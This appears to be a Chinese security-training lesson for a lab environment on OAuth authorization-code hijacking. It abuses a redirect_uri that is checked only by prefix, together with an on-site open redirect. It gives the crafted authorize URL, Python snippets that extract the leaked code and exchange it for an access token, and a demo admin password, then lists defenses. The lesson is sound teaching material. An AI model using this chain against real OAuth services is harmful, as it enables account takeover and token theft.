---
slug: oauth-chain
order: 7
title: OAuth 授权码链：redirect_uri 与跳转泄露
minutes: 11
script: scripts/python/07_oauth_chain.py
labs: oauth-redirect
tags: OAuth, redirect_uri, 授权码
summary: 以管理员登录后利用宽松的 redirect_uri 校验，逐步观察 302，劫持授权码并换取访问令牌。
---

## 学习目标

- 理解 OAuth 2.0 授权码流程中的 `client_id`、`redirect_uri`、`code` 与 `state`；
- 使用 `allow_redirects=False` 逐步检查跳转链；
- 把泄露的授权码换成 access token 并访问受保护接口。

## 运行

```bash
python scripts/python/07_oauth_chain.py
```

脚本默认使用靶场管理员演示账号 `admin / Starport@2024` 登录，打开：

```text
/oauth/authorize?client_id=portal&response_type=code&state=python-lab
  &redirect_uri=http://127.0.0.1:8401/open?to=/oauth/leak
```

## 关键步骤

```python
authorize = session.get(f"{base}/oauth/authorize", params={...}, allow_redirects=False, timeout=args.timeout)
first_redirect = urlsplit(authorize.headers["Location"], base)
leak_redirect = session.get(authorize.headers["Location"], allow_redirects=False, timeout=args.timeout)
code = parse_qs(urlsplit(leak_redirect.headers["Location"]).query)["code"][0]
```

服务端只检查 `redirect_uri` 是否以本站 origin 开头，因此 `/open?to=/oauth/leak` 被视为合法；`/open` 又是站内跳转白名单接口，导致 code 最终被带到攻击者页面地址。脚本不自动跟随重定向，而是逐步取出 `Location`，这比单纯打印最终页面更清晰。

## 换取令牌

```python
token_response = session.post(
    f"{base}/oauth/token",
    json={"grant_type": "authorization_code", "client_id": "portal", "code": code},
    timeout=args.timeout,
)
```

真实场景中，授权码是一次性、短时效的；拿到 code 后要尽快交换，且 `state` 应该做完整校验。

## 防御要点

- `redirect_uri` 必须与注册值做精确匹配，而不是前缀匹配；
- 不要把用户控制的 `/open?to=...` 当作可信跳转；
- PKCE（S256）应成为公共客户端默认；
- 授权码单次使用、短 TTL，并绑定客户端与用户会话。

## 对应关卡

- [oauth-redirect](#/labs/oauth-redirect)

## 练习

1. 修改 `--state`，观察服务端是否校验；
2. 把脚本改成 `allow_redirects=True`，解释为什么不利于调试；
3. 阅读指南《认证、会话与 JWT》，补充授权码劫持的完整防御。
